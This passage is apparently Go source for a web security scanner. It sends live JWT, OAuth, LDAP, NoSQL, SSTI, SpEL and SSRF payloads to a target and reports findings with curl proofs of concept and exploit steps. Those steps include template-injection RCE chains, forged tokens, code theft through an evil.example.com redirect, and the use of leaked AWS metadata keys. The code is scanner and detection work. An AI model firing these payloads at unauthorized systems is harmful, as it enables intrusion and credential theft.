package scanner

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// ============================================================
//  JWT Checks
// ============================================================

func (s *Scanner) checkJWTNoneAlg(target string, client *http.Client) []Finding {
	body, _, err := doGet(client, target)
	if err != nil {
		return nil
	}
	token := extractJWT(body)
	if token == "" {
		return nil
	}
	forged := forgeNoneAlg(token)
	if forged == "" {
		return nil
	}
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Authorization", "Bearer "+forged)
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	if resp.StatusCode == 200 {
		cves := LookupCVEs("jwt-none-alg", s.CVEDBPath)
		return []Finding{withRaw(resp, "", Finding{
			CheckName:  "jwt-none-alg",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceHigh,
			URL:        target,
			Payload:    forged,
			Evidence:   fmt.Sprintf("Server accepted forged none-algorithm JWT (HTTP %d)", resp.StatusCode),
			Description: "JWT algorithm confusion: server accepts 'none' algorithm, allowing authentication bypass " +
				"without a valid signature. An attacker can craft arbitrary claims.",
			Remediation: "Explicitly whitelist accepted algorithms on the server side. " +
				"Reject JWTs with alg=none or alg=None. Use a library that enforces algorithm verification.",
			PoC: fmt.Sprintf("curl -H 'Authorization: Bearer %s' '%s'", forged, target),
			ExploitSteps: []string{
				"1. Capture a valid JWT from any authenticated response or cookie",
				"2. Base64-decode the header, change {\"alg\":\"HS256\"} to {\"alg\":\"none\"}",
				"3. Re-encode header, keep original payload, strip signature (keep trailing dot)",
				"4. Send forged token: Authorization: Bearer <header>.<payload>.",
				"5. If 200/authenticated response returned — authentication is fully bypassed",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/web-security/jwt", "https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/"},
		})}
	}
	return nil
}

func (s *Scanner) checkJWTRS256HS256(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}
	token := extractJWT(body)
	if token == "" {
		return nil
	}
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil
	}
	headerJSON, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return nil
	}
	if !strings.Contains(string(headerJSON), "RS256") {
		return nil
	}
	cves := LookupCVEs("jwt-rs256-hs256", s.CVEDBPath)
	return []Finding{withRaw(resp, body, Finding{
		CheckName:  "jwt-rs256-hs256",
		Severity:   SeverityHigh,
		CVSS:       8.1,
		Confidence: ConfidenceMedium,
		URL:        target,
		Payload:    token,
		Evidence:   "RS256-signed JWT detected — vulnerable to algorithm confusion if server uses public key as HMAC secret",
		Description: "JWT RS256→HS256 algorithm confusion: if the server's RS256 public key is known, " +
			"an attacker can re-sign the token with HS256 using the public key as the HMAC secret, " +
			"producing a valid signature accepted by vulnerable JWT libraries.",
		Remediation: "Pin the expected algorithm server-side. Never derive the verification key from the token header. " +
			"Use libraries that do not accept algorithm changes across token lifetimes.",
		PoC: "# Requires the server's RS256 public key (often at /.well-known/jwks.json)\n" +
			"python3 -c \"\nimport jwt, base64\npubkey = open('pubkey.pem').read()\n" +
			"payload = jwt.decode(token, options={'verify_signature':False})\n" +
			"forged = jwt.encode(payload, pubkey, algorithm='HS256')\nprint(forged)\"",
		ExploitSteps: []string{
			"1. Obtain the RS256 public key from JWKS endpoint (/.well-known/jwks.json) or certificate",
			"2. Decode the JWT payload without verification to read claims",
			"3. Modify claims (e.g. elevate role, change user ID)",
			"4. Re-sign with HS256 using the public key bytes as the HMAC secret",
			"5. Send the forged token — vulnerable servers verify it successfully",
		},
		CVEs:       cves,
		References: []string{"https://portswigger.net/web-security/jwt/algorithm-confusion"},
	})}
}

func (s *Scanner) checkJWTKIDInjection(target string, client *http.Client) []Finding {
	body, _, err := doGet(client, target)
	if err != nil {
		return nil
	}
	token := extractJWT(body)
	if token == "" {
		return nil
	}
	payloads := []string{
		"../../dev/null",
		"'; SELECT '1",
		"/dev/null",
	}
	for _, kid := range payloads {
		forged := forgeKIDToken(token, kid)
		if forged == "" {
			continue
		}
		req, err := http.NewRequest("GET", target, nil)
		if err != nil {
			continue
		}
		req.Header.Set("Authorization", "Bearer "+forged)
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		resp.Body.Close()
		if resp.StatusCode == 200 {
			cves := LookupCVEs("jwt-kid-injection", s.CVEDBPath)
			return []Finding{withRaw(resp, "", Finding{
				CheckName:  "jwt-kid-injection",
				Severity:   SeverityCritical,
				CVSS:       9.1,
				Confidence: ConfidenceHigh,
				URL:        target,
				Payload:    forged,
				Evidence:   fmt.Sprintf("KID injection payload %q accepted (HTTP 200)", kid),
				Description: "JWT Key ID (kid) injection: the kid header parameter is used in a filesystem or SQL lookup " +
					"without sanitisation. Path traversal to /dev/null yields an empty key, allowing HMAC bypass with an empty secret.",
				Remediation: "Validate and whitelist kid values server-side. Never use kid directly in file paths or SQL queries. " +
					"Use a fixed key store indexed by a safe identifier.",
				PoC: fmt.Sprintf("curl -H 'Authorization: Bearer %s' '%s'", forged, target),
				ExploitSteps: []string{
					"1. Decode JWT header, set kid to '../../dev/null' (path traversal to empty file)",
					"2. Sign token with empty HMAC secret (key = empty string or null bytes)",
					"3. Send forged JWT — server reads empty file as key, HMAC matches",
					"4. Alternatively inject SQL: kid=\"x'; UPDATE users SET role='admin' WHERE '1'='1",
				},
				CVEs:       cves,
				References: []string{"https://portswigger.net/web-security/jwt", "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/"},
			})}
		}
	}
	return nil
}

// ============================================================
//  OAuth Checks
// ============================================================

func (s *Scanner) checkOAuthCSRF(target string, client *http.Client) []Finding {
	oauthPaths := []string{"/oauth/authorize", "/oauth2/authorize", "/auth/oauth", "/connect/authorize", "/login/oauth"}
	for _, p := range oauthPaths {
		u := targetBase(target) + p
		resp, err := client.Get(u)
		if err != nil {
			continue
		}
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 8192))
		resp.Body.Close()
		body := string(b)
		if resp.StatusCode >= 400 {
			continue
		}
		if !strings.Contains(strings.ToLower(body), "state") {
			return []Finding{{
				CheckName:  "oauth-csrf",
				Severity:   SeverityHigh,
				CVSS:       8.0,
				Confidence: ConfidenceMedium,
				URL:        u,
				Evidence:   "OAuth authorization endpoint found without 'state' parameter in response",
				Description: "OAuth CSRF: the authorization endpoint does not enforce a state parameter, " +
					"allowing an attacker to trick a victim into authorising an attacker-controlled OAuth flow, " +
					"resulting in account takeover or privilege escalation.",
				Remediation: "Require and validate a cryptographically random state parameter in every OAuth flow. " +
					"Reject authorization responses where state is missing or does not match the session.",
				PoC: fmt.Sprintf("# Craft a URL without state and trick victim into clicking it:\n"+
					"curl -v '%s?client_id=YOURS&response_type=code&redirect_uri=https://attacker.com/cb'", u),
				ExploitSteps: []string{
					"1. Start an OAuth flow on the attacker's account, note redirect_uri",
					"2. Send the crafted authorization URL (no state) to victim",
					"3. Victim clicks — browser sends authorization code to attacker's redirect_uri",
					"4. Attacker exchanges code for tokens linked to victim's account",
				},
				References: []string{"https://portswigger.net/web-security/oauth", "https://owasp.org/www-project-web-security-testing-guide/"},
			}}
		}
	}
	return nil
}

func (s *Scanner) checkOAuthOpenRedirect(target string, client *http.Client) []Finding {
	oauthPaths := []string{"/oauth/authorize", "/oauth2/authorize", "/auth/oauth"}
	attacker := "https://evil.example.com/callback"
	for _, p := range oauthPaths {
		u := targetBase(target) + p +
			"?response_type=code&client_id=test&redirect_uri=" + url.QueryEscape(attacker)
		resp, err := client.Get(u)
		if err != nil {
			continue
		}
		loc := resp.Header.Get("Location")
		resp.Body.Close()
		if strings.Contains(loc, "evil.example.com") {
			return []Finding{{
				CheckName:  "oauth-redirect-uri",
				Severity:   SeverityCritical,
				CVSS:       9.6,
				Confidence: ConfidenceHigh,
				URL:        u,
				Payload:    attacker,
				Evidence:   fmt.Sprintf("Redirect to attacker domain: Location: %s", loc),
				Description: "OAuth open redirect: the authorization server redirects to an unvalidated redirect_uri, " +
					"allowing an attacker to steal authorization codes and access tokens.",
				Remediation: "Enforce exact-match allowlist validation of redirect_uri against registered values. " +
					"Reject requests with redirect_uri not matching a registered URI byte-for-byte.",
				PoC: fmt.Sprintf("curl -v '%s'", u),
				ExploitSteps: []string{
					"1. Register redirect_uri=https://evil.example.com/callback in authorization request",
					"2. Victim authenticates and consents — code is sent to attacker URL",
					"3. Attacker receives code in their server logs: GET /callback?code=XXXX",
					"4. Exchange code for access_token at token endpoint",
				},
				References: []string{"https://portswigger.net/web-security/oauth", "https://datatracker.ietf.org/doc/html/rfc6749#section-10.6"},
			}}
		}
	}
	return nil
}

// ============================================================
//  Injection Checks
// ============================================================

func (s *Scanner) checkLDAPInjection(target string, client *http.Client) []Finding {
	return forParams(target, []string{"user"}, func(param string) []Finding {
		return s.checkLDAPInjectionParam(target, client, param)
	})
}

func (s *Scanner) checkLDAPInjectionParam(target string, client *http.Client, param string) []Finding {
	payloads := []string{"*)(uid=*))(|(uid=*", "admin)(&)", "*)(objectClass=*"}
	errorSignals := []string{"ldap_search", "LDAP error", "invalid filter", "javax.naming", "LDAPException"}
	for _, p := range payloads {
		testURL := injectParam(target, param, p)
		body, resp, err := doGet(client, testURL)
		if err != nil {
			continue
		}
		for _, sig := range errorSignals {
			if strings.Contains(strings.ToLower(body), strings.ToLower(sig)) {
				cves := LookupCVEs("ldap-injection", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "ldap-injection",
					Severity:   SeverityHigh,
					CVSS:       7.5,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    p,
					Evidence:   fmt.Sprintf("LDAP error signal in response: %q", sig),
					Description: "LDAP Injection: user-supplied input is concatenated into an LDAP filter without escaping, " +
						"allowing manipulation of directory queries for authentication bypass or data extraction.",
					Remediation: "Escape all user input for LDAP using RFC 4515 escaping before constructing filters. " +
						"Use parameterised LDAP APIs (e.g. javax.naming.directory.SearchControls with explicit attributes).",
					PoC: fmt.Sprintf("curl '%s'", testURL),
					ExploitSteps: []string{
						"1. Inject *)(uid=*))(|(uid=* into username field",
						"2. Payload terminates current filter and adds an always-true OR condition",
						"3. LDAP filter becomes (&(uid=*)(uid=*))(|(uid=*)(password=X)) — matches all users",
						"4. Authentication bypass achieved; enumerate all directory entries",
					},
					CVEs:       cves,
					References: []string{"https://owasp.org/www-community/attacks/LDAP_Injection"},
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkPrototypePollution(target string, client *http.Client) []Finding {
	payloads := []string{
		`{"__proto__":{"polluted":true}}`,
		`{"constructor":{"prototype":{"polluted":true}}}`,
	}
	for _, p := range payloads {
		body, resp, err := doPost(client, target, "application/json", p)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && (strings.Contains(body, "polluted") || strings.Contains(body, "__proto__")) {
			cves := LookupCVEs("prototype-pollution", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "prototype-pollution",
				Severity:   SeverityMedium,
				CVSS:       6.5,
				Confidence: ConfidenceMedium,
				URL:        target,
				Payload:    p,
				Evidence:   truncate(body, 300),
				Description: "Prototype Pollution: user-controlled JSON keys containing __proto__ or constructor.prototype " +
					"are merged into application objects, potentially overwriting Object.prototype properties and " +
					"leading to property injection, DoS, or RCE in some frameworks.",
				Remediation: "Sanitise JSON merge operations to block __proto__, constructor, and prototype keys. " +
					"Use Object.create(null) for accumulator objects. Freeze Object.prototype in production.",
				PoC: fmt.Sprintf("curl -X POST -H 'Content-Type: application/json' -d '%s' '%s'", p, target),
				ExploitSteps: []string{
					"1. POST JSON payload with __proto__ key to any JSON endpoint",
					"2. If merged server-side, Object.prototype.polluted becomes true for ALL objects",
					"3. Exploit downstream: bypass auth checks (isAdmin defaults to true), trigger gadget chains",
					"4. In Node.js: prototype pollution can escalate to RCE via template engines",
				},
				CVEs:       cves,
				References: []string{"https://portswigger.net/web-security/prototype-pollution", "https://snyk.io/blog/prototype-pollution-application-vulnerabilities/"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkMassAssignment(target string, client *http.Client) []Finding {
	privilegeFields := []map[string]interface{}{
		{"role": "admin", "is_admin": true, "admin": true},
		{"isAdmin": true, "superuser": true, "privilege": "admin"},
		{"group": "administrators", "permissions": []string{"*"}, "level": 9},
	}
	for _, fields := range privilegeFields {
		b, _ := json.Marshal(fields)
		body, resp, err := doPost(client, target, "application/json", string(b))
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 || resp.StatusCode == 201 {
			payload := string(b)
			for _, key := range []string{"role", "is_admin", "admin", "isAdmin", "privilege"} {
				if strings.Contains(body, "\""+key+"\"") && strings.Contains(body, "admin") {
					cves := LookupCVEs("mass-assignment", s.CVEDBPath)
					return []Finding{withRaw(resp, body, Finding{
						CheckName:  "mass-assignment",
						Severity:   SeverityInfo,
						CVSS:       8.1,
						Confidence: ConfidenceMedium,
						URL:        target,
						Payload:    payload,
						Evidence:   truncate(body, 300),
						Description: "Potential Mass Assignment: the API echoes back privilege-related fields when extra properties " +
							"are submitted. Confirmation requires authenticated testing to verify actual privilege escalation.",
						Remediation: "Use explicit allowlists for model binding (allowedAttributes / permit in Rails, @JsonIgnoreProperties in Spring). " +
							"Never bind raw request bodies directly to persistence models.",
						PoC: fmt.Sprintf("curl -X POST -H 'Content-Type: application/json' -d '%s' '%s'", payload, target),
						ExploitSteps: []string{
							"1. Intercept a registration or profile update request",
							"2. Add role=admin or is_admin=true to the JSON body",
							"3. Submit — if the server echoes back the field or grants admin access, it's vulnerable",
							"4. Verify by accessing admin-only endpoints with the new session",
						},
						CVEs:       cves,
						References: []string{"https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/"},
					})}
				}
			}
		}
	}
	return nil
}

// ============================================================
//  SSTI Extended Checks
// ============================================================

func (s *Scanner) checkSSTITwig(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkSSTITwigParam(target, client, param)
	})
}

func (s *Scanner) checkSSTITwigParam(target string, client *http.Client, param string) []Finding {
	payload := "{{1291*1291}}"
	expected := "1666681"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, expected) {
		cves := LookupCVEs("ssti-twig", s.CVEDBPath)
		return []Finding{withRaw(resp, body, Finding{
			CheckName:  "ssti-twig",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceHigh,
			URL:        testURL,
			Parameter:  param,
			Payload:    payload,
			Evidence:   fmt.Sprintf("Twig expression evaluated: %q → %q", payload, expected),
			Description: "Server-Side Template Injection (Twig/PHP): template expressions are evaluated server-side. " +
				"Twig SSTI can escalate to RCE via filter chaining or _self.env.registerUndefinedFilterCallback.",
			Remediation: "Never pass user input directly into template rendering calls. " +
				"Use Twig sandbox mode. Validate and sanitise all template variables.",
			PoC: fmt.Sprintf("curl '%s'", testURL),
			ExploitSteps: []string{
				"1. Confirm SSTI: inject {{1291*1291}} — output 1666681 confirms Twig",
				"2. Escalate to file read: {{'/etc/passwd'|file_get_contents}}",
				"3. RCE chain: {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
				"4. Exfiltrate /etc/passwd, SSH keys, or execute reverse shell payload",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/research/server-side-template-injection", "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection"},
		})}
	}
	return nil
}

func (s *Scanner) checkSSTIVelocity(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkSSTIVelocityParam(target, client, param)
	})
}

func (s *Scanner) checkSSTIVelocityParam(target string, client *http.Client, param string) []Finding {
	payload := "#set($x=1291*1291)${x}"
	expected := "1666681"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, expected) {
		cves := LookupCVEs("ssti-velocity", s.CVEDBPath)
		return []Finding{withRaw(resp, body, Finding{
			CheckName:  "ssti-velocity",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceHigh,
			URL:        testURL,
			Parameter:  param,
			Payload:    payload,
			Evidence:   fmt.Sprintf("Velocity expression evaluated: %q → %q", payload, expected),
			Description: "SSTI in Apache Velocity: template expressions are evaluated. " +
				"Velocity SSTI escalates to RCE via Runtime.getRuntime().exec() or class loader gadgets.",
			Remediation: "Disable Velocity uberspect features that expose Runtime. " +
				"Run Velocity in secure/restricted mode. Sanitise all template variables.",
			PoC: fmt.Sprintf("curl '%s'", testURL),
			ExploitSteps: []string{
				"1. Confirm: inject #set($x=1291*1291)${x} — output 1666681 confirms Velocity",
				"2. RCE: #set($e=$class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke($class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id'))",
				"3. Read output via reflection: convert InputStream to String",
				"4. Use ysoserial VELOCITY gadget chain for cleaner exploitation",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/research/server-side-template-injection"},
		})}
	}
	return nil
}

func (s *Scanner) checkSSTIHandlebars(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkSSTIHandlebarsParam(target, client, param)
	})
}

func (s *Scanner) checkSSTIHandlebarsParam(target string, client *http.Client, param string) []Finding {
	payload := "{{#with 'constructor'}}{{#with split as |a|}}{{a.pop}}{{/with}}{{/with}}"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && (strings.Contains(body, "function") || strings.Contains(body, "native code")) {
		cves := LookupCVEs("ssti-handlebars", s.CVEDBPath)
		return []Finding{withRaw(resp, body, Finding{
			CheckName:  "ssti-handlebars",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceMedium,
			URL:        testURL,
			Parameter:  param,
			Payload:    payload,
			Evidence:   truncate(body, 200),
			Description: "SSTI in Handlebars.js: template helpers bypass sandbox and expose JavaScript runtime objects. " +
				"Escalates to RCE via process.mainModule.require('os').execSync().",
			Remediation: "Update Handlebars to latest version (CVE-2019-19919 patched in 4.5.3+). " +
				"Use precompiled templates only. Never compile user-provided template strings at runtime.",
			PoC: fmt.Sprintf("curl '%s'", testURL),
			ExploitSteps: []string{
				"1. Confirm: inject constructor probe — function/native code in response confirms Handlebars runtime access",
				"2. Build RCE chain via prototype chain access to process.mainModule",
				"3. Execute: require('os').execSync('id').toString()",
				"4. Encoded RCE payload to avoid WAF: split string literals across helpers",
			},
			CVEs:       cves,
			References: []string{"https://portswigger.net/research/server-side-template-injection", "https://nvd.nist.gov/vuln/detail/CVE-2019-19919"},
		})}
	}
	return nil
}

// ============================================================
//  Injection: NoSQL / Spring EL
// ============================================================

func (s *Scanner) checkNoSQLMongoDB(target string, client *http.Client) []Finding {
	// Pre-check: GET the endpoint and verify it contains login-related indicators
	// before sending NoSQL operator payloads that are meaningless against non-login pages.
	pageBody, _, getErr := doGet(client, target)
	if getErr != nil {
		return nil
	}
	pageLower := strings.ToLower(pageBody)
	loginIndicators := []string{
		"password", "passwd", "login", "signin", "sign_in", "sign-in",
		"authenticate", "auth", "credentials",
	}
	hasLoginIndicator := false
	for _, ind := range loginIndicators {
		if strings.Contains(pageLower, ind) {
			hasLoginIndicator = true
			break
		}
	}
	if !hasLoginIndicator {
		return nil
	}

	payloads := []struct {
		body        string
		contentType string
	}{
		{`{"username":{"$gt":""},"password":{"$gt":""}}`, "application/json"},
		{`{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}`, "application/json"},
		{`username[$gt]=&password[$gt]=`, "application/x-www-form-urlencoded"},
	}
	for _, p := range payloads {
		body, resp, err := doPost(client, target, p.contentType, p.body)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && !strings.Contains(strings.ToLower(body), "invalid") &&
			!strings.Contains(strings.ToLower(body), "incorrect") {
			cves := LookupCVEs("nosql-injection", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "nosql-mongodb",
				Severity:   SeverityCritical,
				CVSS:       9.1,
				Confidence: ConfidenceHigh,
				URL:        target,
				Payload:    p.body,
				Evidence:   truncate(body, 300),
				Description: "MongoDB NoSQL Injection: operator injection via $gt/$ne bypasses authentication. " +
					"All user accounts become accessible without knowing any password.",
				Remediation: "Sanitise JSON input to block MongoDB operators ($gt, $ne, $regex, $where). " +
					"Use a schema validator (e.g. mongoose). Reject objects where scalar strings are expected.",
				PoC: fmt.Sprintf("curl -X POST -H 'Content-Type: %s' -d '%s' '%s'", p.contentType, p.body, target),
				ExploitSteps: []string{
					"1. POST {\"username\":{\"$ne\":\"x\"},\"password\":{\"$ne\":\"x\"}} to login endpoint",
					"2. $ne operator makes query match ALL users where username != x — returns first user",
					"3. Iterate: use $gt with field values to enumerate all user records",
					"4. Extract passwords/tokens via $regex operator (character-by-character blind extraction)",
				},
				CVEs:       cves,
				References: []string{"https://owasp.org/www-project-web-security-testing-guide/", "https://portswigger.net/web-security/nosql-injection"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkSpringELInjection(target string, client *http.Client) []Finding {
	return forParams(target, []string{"name"}, func(param string) []Finding {
		return s.checkSpringELInjectionParam(target, client, param)
	})
}

func (s *Scanner) checkSpringELInjectionParam(target string, client *http.Client, param string) []Finding {
	payload := "${1291*1291}"
	expected := "1666681"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, expected) {
		cves := LookupCVEs("spring-el-injection", s.CVEDBPath)
		return []Finding{withRaw(resp, body, Finding{
			CheckName:  "spring-el-injection",
			Severity:   SeverityCritical,
			CVSS:       9.8,
			Confidence: ConfidenceHigh,
			URL:        testURL,
			Parameter:  param,
			Payload:    payload,
			Evidence:   "Spring EL expression ${1291*1291} evaluated to " + expected,
			Description: "Spring Expression Language (SpEL) injection: user input is evaluated as a SpEL expression, " +
				"leading to RCE via T(java.lang.Runtime).getRuntime().exec() or reflection gadgets.",
			Remediation: "Never evaluate user input as SpEL expressions. " +
				"Use SimpleEvaluationContext (restricted) instead of StandardEvaluationContext for user data. " +
				"Upgrade Spring Framework (CVE-2018-1270 requires 5.0.5+, CVE-2022-22963 requires 5.3.18+).",
			PoC: fmt.Sprintf("curl '%s'", testURL),
			ExploitSteps: []string{
				"1. Confirm: inject ${1291*1291} — output 1666681 confirms SpEL evaluation",
				"2. RCE: ${T(java.lang.Runtime).getRuntime().exec('id')}",
				"3. Read output: ${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\\\A').next()}",
				"4. Alternatively trigger via HTTP header in Spring Cloud Function (CVE-2022-22963)",
			},
			CVEs:       cves,
			References: []string{"https://gosecure.ai/blog/2017/12/19/exploiting-spring-mvc-xml-external-entity-injection/"},
		})}
	}
	return nil
}

// ============================================================
//  File/Info Exposure Checks
// ============================================================

func (s *Scanner) checkGitExposure(target string, client *http.Client) []Finding {
	paths := []string{"/.git/HEAD", "/.git/config", "/.git/COMMIT_EDITMSG", "/.git/index"}
	for _, p := range paths {
		u := targetBase(target) + p
		body, resp, err := doGet(client, u)
		if err != nil || resp == nil || resp.StatusCode != 200 {
			continue
		}
		if strings.Contains(body, "ref:") || strings.Contains(body, "[core]") ||
			strings.Contains(body, "repositoryformatversion") {
			cves := LookupCVEs("git-exposure", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "git-exposure",
				Severity:   SeverityHigh,
				CVSS:       7.5,
				Confidence: ConfidenceHigh,
				URL:        u,
				Evidence:   truncate(body, 200),
				Description: "Git repository exposed: .git directory is publicly accessible. " +
					"Full source code, secrets, commit history, and configuration can be reconstructed.",
				Remediation: "Block access to .git directory in web server configuration. " +
					"Nginx: location ~ /\\.git { deny all; } Apache: Deny from all in <Directory .git>. " +
					"Rotate all credentials found in repository history.",
				PoC: fmt.Sprintf("git clone --no-checkout '%s/.git' /tmp/repo-dump\n"+
					"cd /tmp/repo-dump && git checkout .", targetBase(target)),
				ExploitSteps: []string{
					"1. Confirm: GET /.git/HEAD — should return 'ref: refs/heads/main'",
					"2. Use git-dumper or GitHack to reconstruct full repository",
					"3. Search history for secrets: git log --all -p | grep -i 'password\\|secret\\|key'",
					"4. Extract environment files, private keys, API tokens from commit history",
				},
				CVEs:       cves,
				References: []string{"https://github.com/arthaud/git-dumper", "https://owasp.org/www-project-web-security-testing-guide/"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkEnvFileExposure(target string, client *http.Client) []Finding {
	paths := []string{"/.env", "/.env.local", "/.env.production", "/.env.backup", "/config/.env", "/app/.env"}
	for _, p := range paths {
		u := targetBase(target) + p
		body, resp, err := doGet(client, u)
		if err != nil || resp == nil || resp.StatusCode != 200 {
			continue
		}
		if strings.Contains(body, "=") && (strings.Contains(strings.ToUpper(body), "KEY") ||
			strings.Contains(strings.ToUpper(body), "SECRET") || strings.Contains(strings.ToUpper(body), "PASSWORD") ||
			strings.Contains(strings.ToUpper(body), "DB_") || strings.Contains(strings.ToUpper(body), "TOKEN")) {
			cves := LookupCVEs("env-file-exposure", s.CVEDBPath)
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "env-file-exposure",
				Severity:   SeverityCritical,
				CVSS:       9.8,
				Confidence: ConfidenceHigh,
				URL:        u,
				Evidence:   truncate(body, 400),
				Description: "Environment file exposed: .env file containing application secrets is publicly readable. " +
					"Database credentials, API keys, JWT secrets, and cloud provider tokens are directly accessible.",
				Remediation: "Block access to .env files in web server configuration. " +
					"Move secrets to a secrets manager (Vault, AWS Secrets Manager). " +
					"Immediately rotate all credentials found in the file.",
				PoC: fmt.Sprintf("curl -s '%s'", u),
				ExploitSteps: []string{
					"1. Read full .env file: curl " + u,
					"2. Extract database connection string — connect directly to DB from attacker host",
					"3. Use JWT_SECRET to forge admin tokens for the application",
					"4. Use cloud credentials (AWS_ACCESS_KEY_ID etc.) to access cloud infrastructure",
				},
				CVEs:       cves,
				References: []string{"https://owasp.org/www-project-top-ten/", "https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/http/env_scanner.rb"},
			})}
		}
	}
	return nil
}

func (s *Scanner) checkBackupFileExposure(target string, client *http.Client) []Finding {
	u, err := url.Parse(target)
	if err != nil {
		return nil
	}
	path := u.Path
	if path == "" || path == "/" {
		path = "/index"
	}
	base := strings.TrimSuffix(path, "/")
	extensions := []string{".bak", ".old", ".backup", ".orig", ".copy", ".tmp", "~", ".swp"}
	for _, ext := range extensions {
		testURL := targetBase(target) + base + ext
		body, resp, err := doGet(client, testURL)
		if err != nil || resp == nil || resp.StatusCode != 200 {
			continue
		}
		if len(body) > 100 {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:  "backup-file-exposure",
				Severity:   SeverityMedium,
				CVSS:       5.3,
				Confidence: ConfidenceMedium,
				URL:        testURL,
				Evidence:   fmt.Sprintf("Backup file accessible (%d bytes)", len(body)),
				Description: "Backup file exposure: a backup copy of a source file is publicly accessible. " +
					"Source code, credentials, or application logic may be disclosed.",
				Remediation: "Remove backup files from web root. Add *.bak, *.old, *.backup to web server deny rules.",
				PoC:         fmt.Sprintf("curl -s '%s'", testURL),
				References:  []string{"https://owasp.org/www-project-web-security-testing-guide/"},
			})}
		}
	}
	return nil
}

// ============================================================
//  Infrastructure Checks
// ============================================================

func (s *Scanner) checkCloudMetadata(target string, client *http.Client) []Finding {
	metadataURLs := []string{
		"http://169.254.169.254/latest/meta-data/",
		"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		"http://metadata.google.internal/computeMetadata/v1/?recursive=true",
		"http://169.254.169.254/metadata/instance?api-version=2021-02-01",
	}
	ssrfParams := paramsOr(target, "url", "redirect", "target", "dest", "path", "uri", "src", "fetch", "load", "api")
	for _, param := range ssrfParams {
		for _, metaURL := range metadataURLs {
			testURL := injectParam(target, param, metaURL)
			body, resp, err := doGet(client, testURL)
			if err != nil || resp == nil || resp.StatusCode != 200 {
				continue
			}
			if strings.Contains(body, "ami-") || strings.Contains(body, "instance-id") ||
				strings.Contains(body, "AccessKeyId") || strings.Contains(body, "project-id") {
				cves := LookupCVEs("cloud-metadata-ssrf", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "cloud-metadata-ssrf",
					Severity:   SeverityCritical,
					CVSS:       9.9,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    metaURL,
					Evidence:   truncate(body, 400),
					Description: "Cloud metadata SSRF: the application fetches the cloud instance metadata endpoint, " +
						"exposing IAM credentials, instance identity, and cloud provider tokens. " +
						"AWS IMDSv1 returns temporary IAM keys that grant cloud API access.",
					Remediation: "Enforce IMDSv2 (require X-aws-ec2-metadata-token header). " +
						"Block outbound requests to 169.254.169.254 at the network level. " +
						"Validate and restrict URL parameters to allowlisted domains.",
					PoC: fmt.Sprintf("curl '%s'", testURL),
					ExploitSteps: []string{
						"1. Confirm metadata access: response contains ami-id, instance-id, or AccessKeyId",
						"2. GET /latest/meta-data/iam/security-credentials/ — lists IAM role names",
						"3. GET /latest/meta-data/iam/security-credentials/<ROLE> — returns temporary AWS keys",
						"4. Configure AWS CLI with leaked keys: export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...",
						"5. Enumerate cloud resources: aws s3 ls, aws ec2 describe-instances, aws iam list-roles",
					},
					CVEs:       cves,
					References: []string{"https://portswigger.net/web-security/ssrf", "https://hackingthe.cloud/aws/exploitation/ec2-metadata-ssrf/"},
